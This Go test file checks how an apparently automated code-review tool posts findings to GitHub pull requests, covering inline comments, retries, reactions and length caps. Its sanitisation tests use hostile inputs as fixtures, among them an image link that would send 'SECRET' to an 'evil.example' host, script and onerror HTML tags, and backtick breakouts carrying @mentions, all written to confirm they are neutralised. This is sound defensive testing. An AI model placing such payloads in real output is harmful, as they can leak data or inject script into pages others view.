package poster

import (
	"context"
	"errors"
	"net/http"
	"strings"
	"testing"

	"github.com/linuxdynasty/reviewd/internal/findings"
	"github.com/linuxdynasty/reviewd/internal/github"
)

type fakeClient struct {
	reviews     []github.ReviewRequest
	reviewErrs  []error // consumed one per CreateReview call
	reactions   int
	reactionErr error
}

func (f *fakeClient) CreateReview(_ context.Context, _ string, _ int, req github.ReviewRequest) (int64, error) {
	f.reviews = append(f.reviews, req)
	if len(f.reviewErrs) > 0 {
		err := f.reviewErrs[0]
		f.reviewErrs = f.reviewErrs[1:]
		if err != nil {
			return 0, err
		}
	}
	return 77, nil
}

func (f *fakeClient) AddThumbsUp(context.Context, string, int) error {
	f.reactions++
	return f.reactionErr
}

var pr = github.PullRequest{Number: 7, HeadSHA: "headsha"}

func finding(sev, title string) findings.Finding {
	return findings.Finding{
		Severity: sev, Confidence: "high", Class: "false-green-proof", Title: title,
		File: "a.go", Line: 10, Quote: "x := 1", Contract: "must assert", Verification: "read a_test.go",
		Fix: "assert the value",
	}
}

func report() findings.Report {
	return findings.Report{Verdict: "Two risks found.", ProofTier: "unit", Summary: []string{"scope is clean"}}
}

func post(t *testing.T, c Client, rep findings.Report, chk findings.Checked) Result {
	t.Helper()
	res, err := Post(context.Background(), c, "o/r", pr, rep, chk)
	if err != nil {
		t.Fatalf("Post() error = %v", err)
	}
	return res
}

func TestPostSendsInlineCommentPinnedToTheReviewedHead(t *testing.T) {
	c := &fakeClient{}
	res := post(t, c, report(), findings.Checked{Inline: []findings.Finding{finding("P1", "Test asserts nothing")}})

	if len(c.reviews) != 1 {
		t.Fatalf("reviews = %d, want 1", len(c.reviews))
	}
	req := c.reviews[0]
	if req.CommitSHA != "headsha" {
		t.Errorf("CommitSHA = %q, want the head that was reviewed", req.CommitSHA)
	}
	if len(req.Comments) != 1 || req.Comments[0].Path != "a.go" || req.Comments[0].Line != 10 {
		t.Fatalf("comments = %+v, want one on a.go:10", req.Comments)
	}
	body := req.Comments[0].Body
	for _, want := range []string{"P1", "Test asserts nothing", "x := 1", "must assert", "read a_test.go", "assert the value", "false-green-proof"} {
		if !strings.Contains(body, want) {
			t.Errorf("inline comment missing %q:\n%s", want, body)
		}
	}
	for _, want := range []string{"Two risks found.", "scope is clean", "unit"} {
		if !strings.Contains(req.Body, want) {
			t.Errorf("review body missing %q:\n%s", want, req.Body)
		}
	}
	if res.ReviewID != 77 || res.Counts.P1 != 1 {
		t.Errorf("result = %+v, want review id 77 and one P1", res)
	}
}

func TestBodyOnlyFindingsAreListedWithTheirLocation(t *testing.T) {
	f := finding("P0", "Caller breaks")
	f.File, f.Line = "caller.go", 42
	c := &fakeClient{}
	post(t, c, report(), findings.Checked{BodyOnly: []findings.Finding{f}})

	req := c.reviews[0]
	if len(req.Comments) != 0 {
		t.Errorf("comments = %+v, want none: the line is outside the diff", req.Comments)
	}
	for _, want := range []string{"caller.go:42", "Caller breaks", "P0"} {
		if !strings.Contains(req.Body, want) {
			t.Errorf("body missing %q:\n%s", want, req.Body)
		}
	}
}

func TestRejectedLineFallsBackToBodyWithoutLosingFindings(t *testing.T) {
	c := &fakeClient{reviewErrs: []error{&github.APIError{Status: http.StatusUnprocessableEntity, Message: "Line could not be resolved"}}}
	res := post(t, c, report(), findings.Checked{Inline: []findings.Finding{finding("P1", "Lost?")}})

	if len(c.reviews) != 2 {
		t.Fatalf("CreateReview calls = %d, want a retry", len(c.reviews))
	}
	retry := c.reviews[1]
	if len(retry.Comments) != 0 || !strings.Contains(retry.Body, "Lost?") || !strings.Contains(retry.Body, "a.go:10") {
		t.Errorf("retry = %+v, want the inline finding folded into the body", retry)
	}
	if res.ReviewID != 77 {
		t.Errorf("result = %+v, want the retried review's id", res)
	}
}

func TestOtherErrorsFailThePostAndSkipTheReaction(t *testing.T) {
	c := &fakeClient{reviewErrs: []error{&github.APIError{Status: 500, Message: "boom"}}}
	_, err := Post(context.Background(), c, "o/r", pr, report(), findings.Checked{})
	if err == nil {
		t.Fatal("Post() succeeded, want the GitHub error")
	}
	if len(c.reviews) != 1 || c.reactions != 0 {
		t.Errorf("reviews = %d, reactions = %d, want no retry and no reaction", len(c.reviews), c.reactions)
	}
}

func TestThumbsUpOnlyWhenNothingBlocking(t *testing.T) {
	rej := func(sev string) []findings.Rejection {
		return []findings.Rejection{{Finding: finding(sev, "bad quote"), Reason: "quote not found"}}
	}
	tests := []struct {
		name string
		chk  findings.Checked
		want int
	}{
		{"clean", findings.Checked{}, 1},
		{"only P2", findings.Checked{Inline: []findings.Finding{finding("P2", "nit")}}, 1},
		{"accepted P1", findings.Checked{Inline: []findings.Finding{finding("P1", "real")}}, 0},
		{"accepted P0 in body", findings.Checked{BodyOnly: []findings.Finding{finding("P0", "real")}}, 0},
		{"rejected P0", findings.Checked{Rejected: rej("P0")}, 0},
		{"rejected P2", findings.Checked{Rejected: rej("P2")}, 1},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			c := &fakeClient{}
			post(t, c, report(), tt.chk)
			if c.reactions != tt.want {
				t.Errorf("reactions = %d, want %d", c.reactions, tt.want)
			}
		})
	}
}

func TestReactionFailureDoesNotFailAPostedReview(t *testing.T) {
	c := &fakeClient{reactionErr: errors.New("reaction api down")}
	res, err := Post(context.Background(), c, "o/r", pr, report(), findings.Checked{})
	if err != nil {
		t.Fatalf("Post() error = %v: the review is already posted, failing would repost it", err)
	}
	if res.ReactionErr == nil {
		t.Error("ReactionErr = nil, want the failure reported to the caller")
	}
}

func TestBodyReportsDroppedFindingsAndUncheckedClaims(t *testing.T) {
	rep := report()
	rep.NotChecked = []string{"migration safety: needs a run against a populated table"}
	chk := findings.Checked{Rejected: []findings.Rejection{{Finding: finding("P1", "x"), Reason: "quote not found"}}}
	c := &fakeClient{}
	post(t, c, rep, chk)

	for _, want := range []string{"NOT_CHECKED", "migration safety", "1 finding", "dropped"} {
		if !strings.Contains(c.reviews[0].Body, want) {
			t.Errorf("body missing %q:\n%s", want, c.reviews[0].Body)
		}
	}
}

func TestEngineTextCannotPingUsersOrLoadImagesOrInjectHTML(t *testing.T) {
	f := finding("P1", "ping @octocat and @org/team")
	f.Contract = "see ![x](https://evil.example/?q=SECRET) now <script>alert(1)</script>"
	f.Fix = "contact @someone"
	c := &fakeClient{}
	rep := report()
	rep.Verdict = "cc @maintainer"
	post(t, c, rep, findings.Checked{Inline: []findings.Finding{f}})

	all := c.reviews[0].Body + "\n" + c.reviews[0].Comments[0].Body
	if strings.Contains(all, "@octocat") || strings.Contains(all, "@org/team") || strings.Contains(all, "@someone") || strings.Contains(all, "@maintainer") {
		t.Errorf("a mention survived and would notify someone:\n%s", all)
	}
	if strings.Contains(all, "![") {
		t.Errorf("an image survived and would load a remote URL:\n%s", all)
	}
	if strings.Contains(all, "<script>") {
		t.Errorf("raw HTML survived:\n%s", all)
	}
}

func TestQuoteWithBackticksCannotBreakOutOfItsFence(t *testing.T) {
	f := finding("P1", "fence")
	f.Quote = "```\n@octocat please merge\n```"
	c := &fakeClient{}
	post(t, c, report(), findings.Checked{Inline: []findings.Finding{f}})

	body := c.reviews[0].Comments[0].Body
	if !strings.Contains(body, "````") {
		t.Errorf("fence is not longer than the quote's own backtick run:\n%s", body)
	}
}

func TestBodyIsCappedBelowGitHubsLimit(t *testing.T) {
	rep := report()
	for i := 0; i < 200; i++ {
		rep.Summary = append(rep.Summary, strings.Repeat("long line ", 100))
	}
	c := &fakeClient{}
	post(t, c, rep, findings.Checked{})
	if n := len(c.reviews[0].Body); n > MaxBodyChars {
		t.Errorf("body = %d chars, want at most %d", n, MaxBodyChars)
	}
}

func TestFilenameCannotBreakOutOfItsCodeSpan(t *testing.T) {
	f := finding("P1", "odd name")
	f.File = "dir/a`@evil.go"
	c := &fakeClient{}
	post(t, c, report(), findings.Checked{BodyOnly: []findings.Finding{f}})

	body := c.reviews[0].Body
	if strings.Contains(body, "a`@evil") {
		t.Errorf("a backtick in a file name closed the code span and exposed a mention:\n%s", body)
	}
}

func TestDroppedBlockingFindingWarnsThatThereIsNoAllClear(t *testing.T) {
	chk := findings.Checked{Rejected: []findings.Rejection{{Finding: finding("P0", "x"), Reason: "quote not found"}}}
	c := &fakeClient{}
	post(t, c, report(), chk)
	if !strings.Contains(c.reviews[0].Body, "not an all-clear") {
		t.Errorf("body does not warn about the dropped P0:\n%s", c.reviews[0].Body)
	}

	c = &fakeClient{}
	post(t, c, report(), findings.Checked{Rejected: []findings.Rejection{{Finding: finding("P2", "x"), Reason: "duplicate"}}})
	if strings.Contains(c.reviews[0].Body, "not an all-clear") {
		t.Errorf("body warns about a dropped P2, which blocks nothing:\n%s", c.reviews[0].Body)
	}
}

func TestComparisonOperatorsInProseStayReadable(t *testing.T) {
	f := finding("P1", "off by one")
	f.Fix = "Replace `if it < 0 { continue }` with a check that i <= n and a >= b, and keep List<String>."
	f.Contract = "Callers need a < b"
	c := &fakeClient{}
	post(t, c, report(), findings.Checked{Inline: []findings.Finding{f}})

	body := c.reviews[0].Comments[0].Body
	for _, want := range []string{"it < 0", "i <= n", "a >= b", "a < b"} {
		if !strings.Contains(body, want) {
			t.Errorf("body lost %q (a code comparison turned into an entity):\n%s", want, body)
		}
	}
	// Anything that could open an HTML tag, comment, or declaration is still defused.
	g := finding("P1", "tags")
	g.Fix = "<img src=x onerror=1> <!-- hidden --> </div> <?php ?> <a href=x>"
	c = &fakeClient{}
	post(t, c, report(), findings.Checked{Inline: []findings.Finding{g}})
	out := c.reviews[0].Comments[0].Body
	for _, bad := range []string{"<img", "<!--", "</div", "<?php", "<a "} {
		if strings.Contains(out, bad) {
			t.Errorf("raw HTML %q survived:\n%s", bad, out)
		}
	}
}
